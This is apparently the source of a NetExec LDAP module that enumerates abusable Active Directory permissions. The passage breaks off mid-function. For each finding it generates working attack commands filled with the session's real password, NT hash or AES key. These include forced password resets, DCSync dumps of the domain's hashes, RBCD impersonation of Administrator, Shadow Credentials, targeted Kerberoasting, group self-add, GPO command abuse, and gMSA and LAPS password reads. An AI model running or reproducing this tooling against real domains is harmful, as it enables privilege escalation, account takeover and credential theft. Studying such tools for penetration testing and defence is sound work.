import random
import string
import traceback
from enum import Enum
from impacket.ldap import ldaptypes
from impacket.ldap import ldapasn1 as ldapasn1_impacket
from impacket.uuid import bin_to_string
from nxc.helpers.misc import CATEGORY
from nxc.helpers.msada_guids import SCHEMA_OBJECTS, EXTENDED_RIGHTS
from nxc.parsers.ldap_results import parse_result_attributes, sid_to_str
from ldap3.protocol.microsoft import security_descriptor_control

RED = "\033[1;91m"
GREEN = "\033[1;92m"
RESET = "\033[0m"


def _rand_pass():
    upper = random.choices(string.ascii_uppercase, k=3)
    lower = random.choices(string.ascii_lowercase, k=3)
    digits = random.choices(string.digits, k=3)
    specials = random.choices("!@#$%&*", k=3)
    pool = upper + lower + digits + specials
    random.shuffle(pool)
    return "".join(pool)


OBJECT_TYPES_GUID = {}
OBJECT_TYPES_GUID.update(SCHEMA_OBJECTS)
OBJECT_TYPES_GUID.update(EXTENDED_RIGHTS)

WELL_KNOWN_SIDS = {
    "S-1-0-0": "Nobody",
    "S-1-1-0": "Everyone",
    "S-1-5-7": "Anonymous",
    "S-1-5-11": "Authenticated Users",
    "S-1-5-18": "Local System",
    "S-1-5-32-544": "Administrators",
    "S-1-5-32-545": "Users",
    "S-1-5-32-548": "Account Operators",
    "S-1-5-32-549": "Server Operators",
    "S-1-5-32-550": "Print Operators",
    "S-1-5-32-551": "Backup Operators",
    "S-1-5-32-554": "Pre-Windows 2000 Compatible Access",
    "S-1-5-32-555": "Remote Desktop Users",
    "S-1-5-9": "Enterprise Domain Controllers",
}


class RIGHTS_GUID(Enum):
    WriteMembers = "bf9679c0-0de6-11d0-a285-00aa003049e2"
    ResetPassword = "00299570-246d-11d0-a768-00aa006e0529"
    DS_Replication_Get_Changes = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
    DS_Replication_Get_Changes_All = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
    AllowedToAct = "3f78c3e5-f79a-46bd-a0b8-9d18116ddc79"
    Self_Membership = "bf9679c0-0de6-11d0-a285-00aa003049e2"
    User_Account_Restrictions = "4c164200-20c0-11d0-a768-00aa006e0529"
    Validated_SPN = "f3a64788-5306-11d1-a9c5-0000f80367c1"
    Key_Credential_Link = "5b47d60f-6090-40b2-9f37-2a4de88f3063"


ABUSABLE_ACCESS_MASKS = {
    "GenericAll": 0x10000000,
    "GenericWrite": 0x40000000,
    "WriteOwner": 0x00080000,
    "WriteDACL": 0x00040000,
    "WriteProperties": 0x00000020,
    "AllExtendedRights": 0x00000100,
    "Self": 0x00000008,
}

ABUSABLE_EXTENDED_RIGHTS = {
    RIGHTS_GUID.ResetPassword.value: "ForceChangePassword",
    RIGHTS_GUID.WriteMembers.value: "AddMember",
    RIGHTS_GUID.DS_Replication_Get_Changes.value: "DCSync-GetChanges",
    RIGHTS_GUID.DS_Replication_Get_Changes_All.value: "DCSync-GetChangesAll",
    RIGHTS_GUID.AllowedToAct.value: "RBCD",
    RIGHTS_GUID.Key_Credential_Link.value: "ShadowCredentials",
    RIGHTS_GUID.Validated_SPN.value: "TargetedKerberoast",
}

IGNORED_GUIDS = {
    "ab721a53-1e2f-11d0-9819-00aa0040529b",
    "ab721a54-1e2f-11d0-9819-00aa0040529b",
    "edacfd8f-ffb3-11d1-b41d-00a0c968f939",
    "1131f6ab-9c07-11d1-f79f-00c04fc2dcd2",
    "e48d0154-bcf8-11d1-8702-00c04fb96050",
    "bc0ac240-79a9-11d0-9020-00c04fc2d4cf",
    "59ba2f42-79a2-11d0-9020-00c04fc2d3cf",
    "77b5b886-944a-11d1-aebd-0000f80367c1",
    "e45795b2-9455-11d1-aebd-0000f80367c1",
    "e45795b3-9455-11d1-aebd-0000f80367c1",
    "ffa6f046-ca4a-4e42-b180-5231a21be7cd",
    "4c164200-20c0-11d0-a768-00aa006e0529",
    "5f202010-79a5-11d0-9020-00c04fc2d4cf",
    "b8119fd0-04f6-4762-ab7a-4986c76b3f9a",
    "c7407360-20bf-11d0-a768-00aa006e0529",
    "037088f8-0ae1-11d2-b422-00a0c968f939",
    "b7c69e6d-2cc7-11d2-854e-00a0c983f608",
    "9b026da6-0d3c-465c-8bee-5199d7165cba",
    "280f369c-67c7-438e-ae98-1d46f3c6f541",
    "ccc2dc7d-a6ad-4a7a-8846-c04e3cc53501",
    "05c74c5e-4deb-43b4-bd9f-86664c2a7fd5",
}

DEFAULT_SIDS = {
    "S-1-1-0",
    "S-1-5-7",
    "S-1-5-11",
    "S-1-5-10",
    "S-1-3-0",
}

OBJECT_CLASS_FILTERS = {
    "user": "(&(objectCategory=person)(objectClass=user))",
    "computer": "(objectClass=computer)",
    "group": "(objectClass=group)",
    "domain": "(objectClass=domain)",
    "gpo": "(objectClass=groupPolicyContainer)",
    "ou": "(objectClass=organizationalUnit)",
}


def _detect_auth(connection):
    """Detect authentication method from the netexec connection object."""
    use_kcache = getattr(connection, 'use_kcache', False)
    aes_key = getattr(connection, 'aesKey', '') or ''
    nthash = getattr(connection, 'nthash', '') or ''
    kerberos = getattr(connection, 'kerberos', False)
    password = getattr(connection, 'password', '') or ''

    if use_kcache:
        return {"method": "ccache"}
    if aes_key:
        return {"method": "aeskey", "aes_key": aes_key}
    if nthash:
        return {"method": "hash", "nthash": nthash}
    if kerberos:
        return {"method": "kerbpass", "password": password}
    return {"method": "password", "password": password}


def _pw(auth):
    """Return the actual password/credential or <PASS> placeholder."""
    return auth.get("password") or "<PASS>"


def _impacket_auth(d, u, auth, target=None):
    """Auth string for impacket tools. Optional target appended as @target."""
    m = auth["method"]
    at = f"@{target}" if target else ""
    if m == "ccache":
        return f"{d}/{u}{at} -k -no-pass"
    if m == "aeskey":
        return f"{d}/{u}{at} -k -aesKey {auth['aes_key']}"
    if m == "hash":
        return f"{d}/{u}{at} -hashes :{auth['nthash']}"
    if m == "kerbpass":
        return f"{d}/{u}:{_pw(auth)}{at} -k"
    return f"{d}/{u}:{_pw(auth)}{at}"


def _certipy_auth(d, u, auth):
    m = auth["method"]
    if m == "ccache":
        return f"-u {u}@{d} -no-pass -k"
    if m == "aeskey":
        return f"-u {u}@{d} -key {auth['aes_key']} -k"
    if m == "hash":
        return f"-u {u}@{d} -hashes :{auth['nthash']}"
    return f"-u {u}@{d} -p '{_pw(auth)}'"


def _nxc_auth(u, auth):
    m = auth["method"]
    if m == "ccache":
        return f"-u {u} -k --use-kcache"
    if m == "aeskey":
        return f"-u {u} -k --aes-key {auth['aes_key']}"
    if m == "hash":
        return f"-u {u} -H {auth['nthash']}"
    if m == "kerbpass":
        return f"-u {u} -p '{_pw(auth)}' -k"
    return f"-u {u} -p '{_pw(auth)}'"


def _netrpc_auth(d, u, auth, dc):
    m = auth["method"]
    if m == "ccache":
        return f"-k -S {dc}"
    if m == "aeskey":
        return f"-k -S {dc}"
    if m == "hash":
        return f"-U \"{d}/{u}%{auth['nthash']}\" --pw-nt-hash -S {dc}"
    if m == "kerbpass":
        return f"-U \"{d}/{u}\" -k -S {dc}"
    return f"-U \"{d}/{u}\" -S {dc}"


def _bloodyad_auth(d, u, auth, dc):
    m = auth["method"]
    if m == "ccache":
        return f"-d {d} -u {u} -k --host {dc}"
    if m == "aeskey":
        return f"-d {d} -u {u} --aes-key {auth['aes_key']} --host {dc}"
    if m == "hash":
        return f"-d {d} -u {u} --hashes :{auth['nthash']} --host {dc}"
    return f"-d {d} -u {u} -p '{_pw(auth)}' --host {dc}"


def _script_auth(d, u, auth):
    """Auth flags for Python scripts (targetedKerberoast, pywhisker, pyGPOAbuse)."""
    m = auth["method"]
    if m == "ccache":
        return f"-d {d} -u {u} --no-pass"
    if m == "aeskey":
        return f"-d {d} -u {u} -aesKey {auth['aes_key']}"
    if m == "hash":
        return f"-d {d} -u {u} --hashes :{auth['nthash']}"
    return f"-d {d} -u {u} -p '{_pw(auth)}'"


_TYPE_RIGHTS = {
    "ForceChangePassword": {"user"},
    "TargetedKerberoast": {"user"},
    "ShadowCredentials": {"user", "computer"},
    "RBCD": {"user", "computer"},
    "AddMember": {"group"},
    "DCSync-GetChanges": {"domain"},
    "DCSync-GetChangesAll": {"domain"},
}


def _filter_rights(rights, obj_type):
    """Remove rights that don't apply to this object type."""
    return {r for r in rights if obj_type in _TYPE_RIGHTS.get(r, {"user", "computer", "group", "domain", "ou", "gpo"})}


def _abuse_info(rights, obj_type, target, dc, domain, user, auth):
    """Return exploitation guidance lines for a set of rights on a target, like BloodHound Abuse Info."""
    lines = []
    t = target
    u = user
    d = domain
    newpw = _rand_pass()
    ia = _impacket_auth(d, u, auth)
    ca = _certipy_auth(d, u, auth)
    na = _nxc_auth(u, auth)
    ra = _netrpc_auth(d, u, auth, dc)
    ba = _bloodyad_auth(d, u, auth, dc)
    sa = _script_auth(d, u, auth)

    if "GenericAll" in rights:
        if obj_type == "user":
            lines.append(f"  [GenericAll on User] Full control over {t}. You can:")
            lines.append(f"    - Force password reset:  net rpc password '{t}' '{newpw}' {ra}")
            lines.append(f"    - Targeted kerberoast:   python3 targetedKerberoast.py {sa} --request-user {t}")
            lines.append(f"    - Shadow Credentials:    certipy shadow auto {ca} -account {t}")
        elif obj_type == "computer":
            lines.append(f"  [GenericAll on Computer] Full control over {t}. You can:")
            lines.append(f"    - RBCD attack:  impacket-rbcd -delegate-from <CONTROLLED$> -delegate-to {t} -action write {ia}")
            lines.append(f"                    impacket-getST -spn cifs/{t} -impersonate Administrator {d}/<CONTROLLED$>:<PASS>")
            lines.append(f"    - Shadow Creds: certipy shadow auto {ca} -account {t}")
        elif obj_type == "group":
            lines.append(f"  [GenericAll on Group] Full control over {t}. You can:")
            lines.append(f"    - Add yourself: net rpc group addmem \"{t}\" \"{u}\" {ra}")
            lines.append(f"    - Or via LDAP: nxc ldap {dc} {na} -M group-mem -o GROUP=\"{t}\" USER=\"{u}\" ACTION=add")
        elif obj_type == "domain":
            lines.append(f"  [GenericAll on Domain] Full control over the domain object. You can:")
            lines.append(f"    - DCSync: impacket-secretsdump {_impacket_auth(d, u, auth, dc)}")
            lines.append(f"    - Or:     nxc smb {dc} {na} --ntds")
        elif obj_type == "gpo":
            lines.append(f"  [GenericAll on GPO] Full control over GPO {t}. You can:")
            lines.append(f"    - Abuse GPO: pyGPOAbuse.py -gpo-id \"{t}\" {sa} -command <CMD>")
        elif obj_type == "ou":
            lines.append(f"  [GenericAll on OU] Full control over OU {t}. Inherit rights to all child objects.")

    if "GenericWrite" in rights:
        if obj_type == "user":
            lines.append(f"  [GenericWrite on User] Write to any attribute of {t}. You can:")
            lines.append(f"    - Targeted kerberoast: python3 targetedKerberoast.py {sa} --request-user {t}")
            lines.append(f"    - Shadow Credentials:  certipy shadow auto {ca} -account {t}")
            lines.append(f"    - Logon script:        Set scriptPath via LDAP to execute code at next logon")
        elif obj_type == "computer":
            lines.append(f"  [GenericWrite on Computer] Write to any attribute of {t}. You can:")
            lines.append(f"    - RBCD attack:  impacket-rbcd -delegate-from <CONTROLLED$> -delegate-to {t} -action write {ia}")
            lines.append(f"    - Shadow Creds: certipy shadow auto {ca} -account {t}")
        elif obj_type == "group":
            lines.append(f"  [GenericWrite on Group] Write attributes of {t}. You can:")
            lines.append(f"    - Add member: net rpc group addmem \"{t}\" \"{u}\" {ra}")

    if "WriteOwner" in rights:
        lines.append(f"  [WriteOwner] Can change owner of {t} to yourself, then grant yourself full control:")
        lines.append(f"    - impacket-owneredit -new-owner {u} -target {t} -action write {ia}")
        lines.append(f"    - impacket-dacledit -target {t} -action write -rights FullControl -principal {u} {ia}")

    if "WriteDACL" in rights:
        lines.append(f"  [WriteDACL] Can modify the DACL of {t}. Grant yourself any rights:")
        lines.append(f"    - Grant FullControl: impacket-dacledit -target {t} -action write -rights FullControl -principal {u} {ia}")
        if obj_type == "domain":
            lines.append(f"    - Grant DCSync:      impacket-dacledit -target-dn \"{target}\" -action write -rights DCSync -principal {u} {ia}")

    if "ForceChangePassword" in rights and obj_type == "user":
        lines.append(f"  [ForceChangePassword] Can reset {t}'s password without knowing the old one:")
        lines.append(f"    - net rpc password '{t}' '{newpw}' {ra}")
        lines.append(f"    - Or: nxc smb {dc} {na} -M change-password -o USER={t} NEWPASS='{newpw}'")

    if "AddMember" in rights and obj_type == "group":
        lines.append(f"  [AddMember] Can add members to group {t}:")
        lines.append(f"    - net rpc group addmem \"{t}\" \"{u}\" {ra}")
        lines.append(f"    - Or via bloodyAD: bloodyAD {ba} add groupMember {t} {u}")

    if "DCSync-GetChanges" in rights or "DCSync-GetChangesAll" in rights:
        lines.append(f"  [DCSync] Replication rights on the domain. If you have BOTH GetChanges + GetChangesAll:")
        lines.append(f"    - impacket-secretsdump {_impacket_auth(d, u, auth, dc)}")
        lines.append(f"    - Or: nxc smb {dc} {na} --ntds")

    if "RBCD" in rights and obj_type in ("computer", "user"):
        lines.append(f"  [RBCD] Can write msDS-AllowedToActOnBehalfOfOtherIdentity on {t}:")
        lines.append(f"    - impacket-rbcd -delegate-from <CONTROLLED$> -delegate-to {t} -action write {ia}")
        lines.append(f"    - impacket-getST -spn cifs/{t} -impersonate Administrator {d}/<CONTROLLED$>:<PASS>")

    if "ShadowCredentials" in rights and obj_type in ("user", "computer"):
        lines.append(f"  [Shadow Credentials] Can write msDS-KeyCredentialLink on {t}:")
        lines.append(f"    - certipy shadow auto {ca} -account {t}")
        lines.append(f"    - Or: pywhisker.py {sa} -t {t} --action add")

    if "TargetedKerberoast" in rights and obj_type == "user":
        lines.append(f"  [Targeted Kerberoast] Can write servicePrincipalName on {t}:")
        lines.append(f"    - python3 targetedKerberoast.py {sa} --request-user {t}")
        lines.append(f"    - Or set SPN manually then: impacket-GetUserSPNs {ia} -request -target-user {t}")

    if "AllExtendedRights" in rights and not any(r in rights for r in ("GenericAll", "ForceChangePassword", "DCSync-GetChanges", "DCSync-GetChangesAll")):
        if obj_type == "user":
            lines.append(f"  [AllExtendedRights on User] Includes ForceChangePassword and more:")
            lines.append(f"    - net rpc password '{t}' '{newpw}' {ra}")
        elif obj_type == "domain":
            lines.append(f"  [AllExtendedRights on Domain] Includes DCSync if combined with other rights:")
            lines.append(f"    - impacket-secretsdump {_impacket_auth(d, u, auth, dc)}")
        elif obj_type == "computer":
            lines.append(f"  [AllExtendedRights on Computer] Can read LAPS passwords if present:")
            lines.append(f"    - nxc ldap {dc} {na} -M laps -o COMPUTER={t}")

    if "WriteProperties" in rights and not any(r in rights for r in ("GenericAll", "GenericWrite")):
        if obj_type == "user":
            lines.append(f"  [WriteProperties on User] Can write attributes of {t}:")
            lines.append(f"    - Targeted kerberoast: python3 targetedKerberoast.py {sa} --request-user {t}")
            lines.append(f"    - Shadow Credentials:  certipy shadow auto {ca} -account {t}")
        elif obj_type == "computer":
            lines.append(f"  [WriteProperties on Computer] Can write attributes of {t}:")
            lines.append(f"    - RBCD: impacket-rbcd -delegate-from <CONTROLLED$> -delegate-to {t} -action write {ia}")
        elif obj_type == "group":
            lines.append(f"  [WriteProperties on Group] Can modify group attributes of {t}:")
            lines.append(f"    - Add member: bloodyAD {ba} add groupMember {t} {u}")

    if "Self" in rights and not any(r in rights for r in ("GenericAll", "GenericWrite")):
        if obj_type == "group":
            lines.append(f"  [Self on Group] Can add yourself to group {t}:")
            lines.append(f"    - net rpc group addmem \"{t}\" \"{u}\" {ra}")

    return lines


class NXCModule:
    """
    Enumerate abusable DACL permissions for the authenticated user across
    AD objects (users, groups, computers, GPOs, OUs, the domain object).
    Uses tokenGroups to resolve nested group memberships so inherited
    group-based rights are detected. Shows exploitation commands for each finding.

    Module by @yourhandle
    """

    name = "dacl_abuse"
    description = "Enumerate DACL abuse paths for the authenticated user with exploitation guidance"
    supported_protocols = ["ldap"]
    category = CATEGORY.ENUMERATION

    def __init__(self):
        self.context = None
        self.module_options = None

    def options(self, context, module_options):
        """
        TARGET_TYPE     Object types to scan: all, user, computer, group, domain, gpo, ou (default: all)
        PRINCIPAL       Override the principal to check (default: authenticated user). Specify a sAMAccountName.
        USER            Alias for PRINCIPAL.
        USER_ALL        Enumerate DACL abuses for ALL domain users. Skips high-priv groups (DA, EA, etc). Set to true.
        GROUPS          Additional group sAMAccountNames to include, comma-separated. Use for ESC13/PAC-injected group memberships.
        OID_GROUPS      Auto-detect OID-to-group linked groups from ADCS config (ESC13). Set to true to enable (default: true).
        """
        self.target_type = module_options.get("TARGET_TYPE", "all").lower()
        self.principal_override = module_options.get("PRINCIPAL", None) or module_options.get("USER", None)
        self.user_all = module_options.get("USER_ALL", "false").lower() == "true"
        self.extra_groups = [g.strip() for g in module_options.get("GROUPS", "").split(",") if g.strip()]
        self.oid_groups = module_options.get("OID_GROUPS", "true").lower() != "false"

    def on_login(self, context, connection):
        self.context = context
        self.connection = connection
        self.domain = connection.domain
        self.dc = connection.host
        self.auth = _detect_auth(connection)

        if self.user_all:
            self._scan_all_users(context, connection)
        else:
            self._scan_single_principal(context, connection)

    def _scan_single_principal(self, context, connection):
        principal_name = self.principal_override or connection.username
        self.user = principal_name

        context.log.success(f"{GREEN}Enumerating DACL abuses for principal: {self.domain}\\{principal_name}{RESET}")

        principal_sids = self._get_principal_sids(principal_name)
        if not principal_sids:
            context.log.fail(f"Could not resolve SIDs for principal: {principal_name}")
            return

        for group_name in self.extra_groups:
            self._resolve_group_sid(group_name, principal_sids)

        if self.oid_groups:
            oid_sids = self._get_oid_linked_groups()
            principal_sids.update(oid_sids)

        context.log.info(f"Principal resolves to {len(principal_sids)} SIDs (user + group memberships)")

        if self.target_type == "all":
            target_types = list(OBJECT_CLASS_FILTERS.keys())
        else:
            if self.target_type not in OBJECT_CLASS_FILTERS:
                context.log.fail(f"Unknown TARGET_TYPE: {self.target_type}. Valid: {', '.join(OBJECT_CLASS_FILTERS.keys())}")
                return
            target_types = [self.target_type]

        total_findings = 0
        for obj_type in target_types:
            findings = self._scan_object_type(obj_type, principal_sids)
            total_findings += len(findings)

        gmsa_findings = self._scan_gmsa(principal_sids)
        total_findings += len(gmsa_findings)

        if total_findings == 0:
            context.log.display("No abusable DACL entries found for this principal.")
        else:
            context.log.success(f"Found {total_findings} abusable DACL entries total.")

    def _scan_all_users(self, context, connection):
        context.log.display("USER_ALL: Enumerating DACL abuses for all domain users...")

        domain_sid = self._get_domain_sid()
        if not domain_sid:
            context.log.fail("Could not resolve domain SID")
            return

        high_priv_sids = {
            f"{domain_sid}-512",    # Domain Admins
            f"{domain_sid}-519",    # Enterprise Admins
            f"{domain_sid}-518",    # Schema Admins
            "S-1-5-32-544",         # BUILTIN\Administrators
            "S-1-5-32-548",         # Account Operators
        }

        all_users = self._get_all_users()
        if not all_users:
            context.log.fail("No domain users found")
            return
        context.log.display(f"Found {len(all_users)} enabled domain users")

        dacl_cache = self._cache_object_dacls(context)
        gmsa_cache = self._cache_gmsa_sds()
        context.log.display(f"Cached {len(dacl_cache)} objects with DACLs, {len(gmsa_cache)} gMSA objects")

        generic_auth = {"method": "password"}
        authed_user = connection.username.lower()
        principals_with_findings = 0
        total_findings = 0

        for user_sam in all_users:
            principal_sids = self._get_principal_sids(user_sam)
            if not principal_sids:
                continue

            if principal_sids & high_priv_sids:
                context.log.debug(f"Skipping high-privilege user: {user_sam}")
                continue

            use_auth = self.auth if user_sam.lower() == authed_user else generic_auth

            user_findings = []
            seen_targets = {}

            for sam, dn, obj_type, aces in dacl_cache:
                if sam.lower() == user_sam.lower():
                    continue
                for sid, rights in aces:
                    if sid in principal_sids:
                        if sam not in seen_targets:
                            seen_targets[sam] = set()
                        new_rights = rights - seen_targets[sam]
                        if new_rights:
                            seen_targets[sam].update(new_rights)
                            user_findings.append((sam, dn, obj_type, new_rights))

            gmsa_hits = []
            for gmsa_sam, gmsa_aces in gmsa_cache:
                for sid in gmsa_aces:
                    if sid in principal_sids:
                        gmsa_hits.append(gmsa_sam)
                        break

            filtered_findings = []
            for sam, dn, otype, rights in user_findings:
                applicable = _filter_rights(rights, otype)
                if applicable:
                    filtered_findings.append((sam, dn, otype, applicable))

            if not filtered_findings and not gmsa_hits:
                continue

            principals_with_findings += 1
            print(f"\n{GREEN}--- {self.domain}\\{user_sam} ---{RESET}")

            for sam, dn, otype, rights in filtered_findings:
                total_findings += 1
                rights_str = ", ".join(sorted(rights))
                print(f"  {RED}{rights_str} on {otype.upper()} {sam}{RESET}")
                abuse_lines = _abuse_info(rights, otype, sam, self.dc, self.domain, user_sam, use_auth)
                for line in abuse_lines:
                    print(f"    {line.strip()}")

            for gmsa_sam in gmsa_hits:
                total_findings += 1
                na = _nxc_auth(user_sam, use_auth)
                ba = _bloodyad_auth(self.domain, user_sam, use_auth, self.dc)
                print(f"  {RED}ReadGMSAPassword on GMSA {gmsa_sam}{RESET}")
                print(f"    [ReadGMSAPassword] Can read the gMSA password of {gmsa_sam}:")
                print(f"      - nxc ldap {self.dc} {na} --gmsa")
                print(f"      - bloodyAD {ba} get object '{gmsa_sam}' --attr msDS-ManagedPassword")

        print()
        if total_findings == 0:
            context.log.display("No abusable DACL entries found for any non-privileged user.")
        else:
            context.log.success(f"Found {total_findings} abusable entries across {principals_with_findings} principals.")

    def _get_domain_sid(self):
        try:
            resp = self.connection.search(
                searchFilter="(objectClass=domain)",
                attributes=["objectSid"],
            )
            parsed = parse_result_attributes(resp)
            if parsed and "objectSid" in parsed[0]:
                raw_sid = parsed[0]["objectSid"]
                return sid_to_str(raw_sid) if isinstance(raw_sid, bytes) else raw_sid
        except Exception as e:
            self.context.log.debug(f"Error getting domain SID: {e}")
        return None

    def _get_all_users(self):
        users = []
        try:
            resp = self.connection.search(
                searchFilter="(&(objectCategory=person)(objectClass=user)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))",
                attributes=["sAMAccountName"],
            )
            parsed = parse_result_attributes(resp)
            for entry in parsed:
                sam = entry.get("sAMAccountName")
                if sam:
                    users.append(sam)
        except Exception as e:
            self.context.log.debug(f"Error getting all users: {e}")
        return users

    def _cache_object_dacls(self, context):
        """Fetch all object DACLs once. Returns list of (sam, dn, obj_type, [(sid, rights)])."""
        cache = []
        target_types = list(OBJECT_CLASS_FILTERS.keys()) if self.target_type == "all" else [self.target_type]

        for obj_type in target_types:
            search_filter = OBJECT_CLASS_FILTERS[obj_type]
            try:
                resp = self.connection.search(
                    searchFilter=search_filter,
                    attributes=["distinguishedName", "sAMAccountName", "nTSecurityDescriptor"],
                    searchControls=security_descriptor_control(sdflags=0x04),
                )
            except Exception:
                continue

            parsed = parse_result_attributes(resp)
            for entry in parsed:
                dn = entry.get("distinguishedName", "UNKNOWN")
                sam = entry.get("sAMAccountName", dn)
                sd_raw = entry.get("nTSecurityDescriptor")
                if not sd_raw:
                    continue
                try:
                    sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=sd_raw)
                    dacl = sd["Dacl"]
                except (Exception, KeyError, IndexError):
                    continue
                if dacl is None:
                    continue

                aces = []
                for ace in dacl["Data"]:
                    ace_type = ace["TypeName"]
                    if ace_type not in ("ACCESS_ALLOWED_ACE", "ACCESS_ALLOWED_OBJECT_ACE"):
                        continue
                    sid = ace["Ace"]["Sid"].formatCanonical()
                    if sid in DEFAULT_SIDS:
                        continue
                    mask = ace["Ace"]["Mask"]["Mask"]
                    if ace_type == "ACCESS_ALLOWED_ACE":
                        rights = self._check_standard_ace(mask)
                    else:
                        rights = self._check_object_ace(ace, mask)
                    if rights:
                        aces.append((sid, rights))

                if aces:
                    cache.append((sam, dn, obj_type, aces))

        return cache

    def _cache_gmsa_sds(self):
        """Fetch gMSA objects and parse msDS-GroupMSAMembership. Returns list of (sam, [allowed_sids])."""
        cache = []
        try:
            resp = self.connection.search(
                searchFilter="(objectClass=msDS-GroupManagedServiceAccount)",
                attributes=["sAMAccountName", "msDS-GroupMSAMembership"],
            )
        except Exception:
            return cache

        parsed = parse_result_attributes(resp)
        for entry in parsed:
            sam = entry.get("sAMAccountName", "UNKNOWN")
            gmsa_sd_raw = entry.get("msDS-GroupMSAMembership")
            if not gmsa_sd_raw:
                continue
            try:
                sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=gmsa_sd_raw)
                dacl = sd["Dacl"]
            except (Exception, KeyError, IndexError):
                continue
            if dacl is None:
                continue

            allowed_sids = []
            for ace in dacl["Data"]:
                if ace["TypeName"] not in ("ACCESS_ALLOWED_ACE", "ACCESS_ALLOWED_OBJECT_ACE"):
                    continue
                sid = ace["Ace"]["Sid"].formatCanonical()
                if sid not in DEFAULT_SIDS:
                    allowed_sids.append(sid)

            if allowed_sids:
                cache.append((sam, allowed_sids))

        return cache

    def _get_principal_sids(self, principal_name):
        sids = set()
        try:
            resp = self.connection.search(
                searchFilter=f"(sAMAccountName={principal_name})",
                attributes=["objectSid", "distinguishedName"],
            )
            parsed = parse_result_attributes(resp)
            if not parsed:
                return sids
            entry = parsed[0]

            user_dn = entry.get("distinguishedName")
            if "objectSid" in entry:
                raw_sid = entry["objectSid"]
                user_sid = sid_to_str(raw_sid) if isinstance(raw_sid, bytes) else raw_sid
                sids.add(user_sid)
                self.context.log.debug(f"User SID: {user_sid}")

            if user_dn:
                try:
                    tg_resp = self.connection.ldap_connection.search(
                        searchBase=user_dn,
                        scope=ldapasn1_impacket.Scope("baseObject"),
                        searchFilter="(objectClass=*)",
                        attributes=["tokenGroups"],
                    )
                    for entry in tg_resp:
                        if not isinstance(entry, ldapasn1_impacket.SearchResultEntry):
                            continue
                        for attribute in entry["attributes"]:
                            if str(attribute["type"]) == "tokenGroups":
                                for val in attribute["vals"].components:
                                    sid_str = sid_to_str(val.__bytes__())
                                    sids.add(sid_str)
                                    self.context.log.debug(f"  tokenGroup SID: {sid_str}")
                    self.context.log.debug(f"Resolved {len(sids) - 1} group SIDs via tokenGroups")
                except Exception as e:
                    self.context.log.debug(f"tokenGroups lookup failed, falling back to memberOf: {e}")
                    self._fallback_group_sids(principal_name, sids)

            sids.add("S-1-1-0")
            sids.add("S-1-5-11")

            for s in sorted(sids):
                self.context.log.debug(f"  Principal SID: {s}")

        except Exception as e:
            self.context.log.debug(f"Error resolving principal SIDs: {e}")
            self.context.log.debug(traceback.format_exc())
        return sids

    def _fallback_group_sids(self, principal_name, sids):
        try:
            resp = self.connection.search(
                searchFilter=f"(sAMAccountName={principal_name})",
                attributes=["memberOf"],
            )
            parsed = parse_result_attributes(resp)
            if not parsed:
                return
            groups = parsed[0].get("memberOf", [])
            if isinstance(groups, str):
                groups = [groups]
            for group_dn in groups:
                try:
                    gresp = self.connection.search(
                        searchFilter=f"(distinguishedName={group_dn})",
                        attributes=["objectSid"],
                    )
                    gparsed = parse_result_attributes(gresp)
                    if gparsed and "objectSid" in gparsed[0]:
                        raw_sid = gparsed[0]["objectSid"]
                        sids.add(sid_to_str(raw_sid) if isinstance(raw_sid, bytes) else raw_sid)
                except Exception:
                    pass
        except Exception as e:
            self.context.log.debug(f"Fallback group resolution failed: {e}")

    def _resolve_group_sid(self, group_name, sids):
        try:
            resp = self.connection.search(
                searchFilter=f"(sAMAccountName={group_name})",
                attributes=["objectSid"],
            )
            parsed = parse_result_attributes(resp)
            if parsed and "objectSid" in parsed[0]:
                raw_sid = parsed[0]["objectSid"]
                group_sid = sid_to_str(raw_sid) if isinstance(raw_sid, bytes) else raw_sid
                sids.add(group_sid)
                self.context.log.display(f"Added extra group: {group_name} -> {group_sid}")
            else:
                self.context.log.fail(f"Could not resolve extra group: {group_name}")
        except Exception as e:
            self.context.log.debug(f"Error resolving extra group {group_name}: {e}")

    def _get_oid_linked_groups(self):
        """Auto-detect groups linked via OID-to-group mapping (ESC13 issuance policies)."""
        sids = set()
        try:
            base_dn = self.connection.baseDN if hasattr(self.connection, 'baseDN') else self.connection._baseDN
            config_dn = f"CN=Configuration,{base_dn}"
            resp = self.connection.search(
                searchFilter="(&(objectClass=msPKI-Enterprise-Oid)(msDS-OIDToGroupLink=*))",
                attributes=["displayName", "cn", "msDS-OIDToGroupLink"],
                baseDN=config_dn,
            )
            parsed = parse_result_attributes(resp)
            for entry in parsed:
                group_dn = entry.get("msDS-OIDToGroupLink")
                if not group_dn:
                    continue
                oid_name = entry.get("displayName", entry.get("cn", "unknown"))
                try:
                    gresp = self.connection.search(
                        searchFilter=f"(distinguishedName={group_dn})",
                        attributes=["objectSid", "sAMAccountName"],
                    )
                    gparsed = parse_result_attributes(gresp)
                    if gparsed and "objectSid" in gparsed[0]:
                        raw_sid = gparsed[0]["objectSid"]
                        group_sid = sid_to_str(raw_sid) if isinstance(raw_sid, bytes) else raw_sid
                        group_name = gparsed[0].get("sAMAccountName", group_dn)
                        sids.add(group_sid)
                        self.context.log.highlight(f"OID-linked group (ESC13): {oid_name} -> {group_name} ({group_sid})")
                except Exception:
                    pass
        except Exception as e:
            self.context.log.debug(f"OID-linked group enumeration failed: {e}")
        return sids

    def _scan_object_type(self, obj_type, principal_sids):
        findings = []
        search_filter = OBJECT_CLASS_FILTERS[obj_type]
        self.context.log.info(f"Scanning {obj_type} objects...")

        try:
            resp = self.connection.search(
                searchFilter=search_filter,
                attributes=["distinguishedName", "sAMAccountName", "objectClass", "nTSecurityDescriptor"],
                searchControls=security_descriptor_control(sdflags=0x04),
            )
        except Exception as e:
            self.context.log.debug(f"Error searching {obj_type}: {e}")
            return findings

        parsed = parse_result_attributes(resp)
        obj_count = len(parsed)
        sd_count = 0
        seen_targets = {}
        for entry in parsed:
            dn = entry.get("distinguishedName", "UNKNOWN")
            sam = entry.get("sAMAccountName", dn)
            sd_raw = entry.get("nTSecurityDescriptor")
            if not sd_raw:
                continue
            sd_count += 1

            try:
                sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=sd_raw)
            except Exception:
                continue

            try:
                dacl = sd["Dacl"]
            except (KeyError, IndexError):
                continue
            if dacl is None:
                continue

            for ace in dacl["Data"]:
                abuse_rights = self._check_ace_abuse(ace, principal_sids)
